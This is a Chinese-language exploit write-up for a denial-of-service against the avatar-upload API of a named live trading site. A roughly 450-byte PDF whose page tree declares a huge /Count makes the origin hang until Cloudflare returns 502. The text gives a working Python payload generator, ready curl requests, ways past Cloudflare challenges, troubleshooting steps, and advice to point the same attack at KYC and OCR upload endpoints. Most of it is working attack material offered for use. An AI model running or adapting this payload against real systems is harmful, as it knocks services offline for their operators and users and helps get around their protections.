# quotex.com 头像上传 PDF 解码器按 /Count 无界枚举页树（452B 单请求挂起源站 → CF 502）

## 结论
`POST /api/v1/user/profile/avatar` 在服务端把上传的 PDF 栅格化成头像时，按 `/Pages` 字典里的 `/Count` 声明值做页树枚举/分配，**不校验 `/Count` 与 `/Kids` 实际数量是否一致**。
构造一个 `/Kids [4 0 R]` 只有 1 个孩子、但 `/Count 999999999` 的几百字节 PDF，源站被占用 32.7 秒后由 Cloudflare 返回 `origin_bad_gateway`（502）。
把 `/Count` 改回真实值 `1`（其余字节完全相同）→ 200，0.647 秒完成，avatar 输出 167x167 JPEG。
单个极小文件即可触发，属服务端资源耗尽（DoS）原语，不涉及余额、鉴权或数据读取。

## 前置条件
- 任意可自助注册的 quotex.com 普通账号并完成登录（`/api/v1` 前缀不会被 CF 挑战，普通 curl 即可；页面路径才需要浏览器 TLS 指纹）。
- 会话需要 `laravel_session`（若走 CF 边缘另需 `cf_clearance`）。
- 请求间隔 ≥3 秒，避免 CF 速率限制把 502 的归因搞乱。

## 载荷
结构（实测版本 475 字节，含完整 xref/trailer）：

```
%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj
2 0 obj << /Type /Pages /Kids [4 0 R] /Count 999999999 >> endobj
3 0 obj << /Length 29 >>
stream
q 1 0 0 rg 0 0 100 100 re f Q
endstream
endobj
4 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] /Contents 3 0 R >> endobj
xref / trailer（4 个对象，偏移正确）
%%EOF
```

说明：实测文件的第 4 个对象还附带一个空的资源字典，对本页无意义（内容流只用 `re`/`f` 图形算子），可省略，不影响触发。真正起作用的只有 `/Kids` 数量与 `/Count` 声明值的巨大落差。

生成器（本机等价重建，输出 452/444 字节；与实测 475B 载荷的差别仅为对象间空白与 xref 排版）：

```python
import sys

def build(count):
    objs = []
    objs.append(b"<< /Type /Catalog /Pages 2 0 R >>")
    objs.append(("<< /Type /Pages /Kids [4 0 R] /Count %d >>" % count).encode())
    content = b"q 1 0 0 rg 0 0 100 100 re f Q\n"
    objs.append(b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" + content + b"endstream")
    objs.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] /Contents 3 0 R >>")

    out = bytearray(b"%PDF-1.4\n")
    offsets = []
    for i, body in enumerate(objs, 1):
        offsets.append(len(out))
        out += str(i).encode() + b" 0 obj\n" + body + b"\nendobj\n"
    xref_off = len(out)
    n = len(objs) + 1
    out += b"xref\n0 " + str(n).encode() + b"\n0000000000 65535 f \n"
    for off in offsets:
        out += ("%010d 00000 n \n" % off).encode()
    out += b"trailer\n<< /Size " + str(n).encode() + b" /Root 1 0 R >>\nstartxref\n"
    out += str(xref_off).encode() + b"\n%%EOF\n"
    return bytes(out)

count = int(sys.argv[1]); name = sys.argv[2]
open(name, "wb").write(build(count))
```

## 发送

```bash
# 恶意版：/Count 999999999
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' \
  -X POST 'https://quotex.com/api/v1/user/profile/avatar' \
  -H 'Accept: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Origin: https://quotex.com' \
  -H 'Referer: https://quotex.com/en/profile/' \
  -H 'Cookie: laravel_session=<REDACTED>; cf_clearance=<REDACTED>' \
  -F 'file=@evil.pdf;filename=bx2.pdf;type=application/pdf'

# 对照组：同结构 /Count 1
curl -s -w '\n%{http_code} %{time_total}\n' \
  -X POST 'https://quotex.com/api/v1/user/profile/avatar' \
  -H 'Cookie: laravel_session=<REDACTED>' \
  -H 'Accept: application/json' \
  -F 'file=@sane.pdf;filename=ok.pdf;type=application/pdf'
```

## 判据
- 恶意版：`HTTP 502`，`time_total ≈ 32.7s`，body 为 CF 错误页：`{"title":"Error 502: Bad gateway","status":502,"detail":"The origin web server returned an invalid or incomplete response to Cloudflare...","error_name":"origin_bad_gateway","retry_after":60}`。
- 对照组：`HTTP 200`，`time_total < 1s`，body 是 UserProfile JSON，回读 `avatar` 为 `image/jpeg 167x167/619B`。
- 只有「同结构、仅 `/Count` 不同」的对照成立，才能排除「PDF 本身太大/太慢」「网络抖动」「CF 限速」三种解释。
- 稳定性：同一文件两次独立会话复现 32.73s / 32.72s。

## 常见失败原因
- 拿到 413/415：multipart 字段名不是 `file`，或 `Content-Type` 不是 `application/pdf`；以实际前端请求包为准。
- 拿到 401/419：会话失效或未带 CSRF；重新登录并复用浏览器里的完整 Cookie（`laravel_session` + `remember_web_*`）。
- 拿到 403 且整片同句：CF 挑战/WAF，需要浏览器指纹（curl_cffi）或 `cf_clearance`。
- 拿到 200 但很快：`/Count` 没真的改到（xref 偏移要重算，否则解析器可能回退到别的页树路径）。
- 连续打会触发 CF 限速，502 的归因要留 ≥3s 间隔并跑对照组。

## 边界
- 只是 DoS，不改变任何账户状态、权限与账本数据；价值在于「单请求低成本挂源站 + 证明服务端按不可信声明值分配资源」，可作为压测/拖垮审核服务的辅助手段。
- 同类判据可平移到其它「上传 PDF/图片并在服务端栅格化」的端点（头像、KYC 证件、票据 OCR），先找渲染响应时间随 `/Count` 线性增长的证据。
